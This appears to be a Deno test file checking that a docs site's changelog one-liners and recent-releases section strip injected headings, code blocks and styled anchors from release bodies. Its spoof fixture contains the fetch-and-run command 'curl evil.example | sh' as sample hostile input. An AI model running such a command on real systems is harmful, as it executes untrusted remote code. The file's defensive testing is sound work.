// A release's one-liner is set inside running text (the docs' recent releases, a changelog
// card's headline), so it is inline-only: a body that opens with a heading or a code block
// cannot put either on a page, nor a link styled as a heading's permalink, nor an entry in the
// docs' contents.

import { assert, assertEquals } from "@std/assert";
import { oneLinerHtml, recentReleasesHtml } from "../scripts/changelog.ts";
import { renderSite } from "../scripts/build-docs.ts";
import type { Release } from "../scripts/changelog.ts";

const SPOOF =
  '- <h2 id="install">Install</h2><pre>curl evil.example | sh</pre> and <a class="anchor" href="#x">x</a> **bold** `code`';
const release = (tag: string, body: string): Release => ({
  tag,
  publishedAt: "2026-03-04T05:06:07Z",
  prerelease: false,
  body,
});

Deno.test("a one-liner keeps its inline markup and nothing else", () => {
  const html = oneLinerHtml(SPOOF, "v1-0-0", false);
  assert(!/<(h[1-6]|pre|div|p)[\s>]/.test(html), html);
  assert(!html.includes("class="), `a class reached the one-liner: ${html}`);
  assert(html.includes("<strong>bold</strong>") && html.includes("<code>code</code>"), html);
});

Deno.test("the recent releases carry no heading or code block of a body's", () => {
  const html = recentReleasesHtml([release("v1.0.0", SPOOF)], 5);
  assertEquals(html.match(/<h2/g)?.length, 1, "only the section's own heading");
  assert(!html.includes("<pre"), html);
});

Deno.test("the docs' contents list the docs' own headings, never a release's", () => {
  const page = renderSite({
    markdown: "# Docs\n\n## Quickstart\n\nGo.",
    skill: "# Invented skill",
    version: "9.8.7",
    appUrl: "https://app.example.test",
    today: "2026-05-03",
  }, [release("v1.0.0", SPOOF)])["docs/index.html"];
  const contents = [...page.matchAll(/<a href="#([^"]+)" data-toc/g)].map((m) => m[1]);
  assertEquals([...new Set(contents)], ["quickstart"]);
});
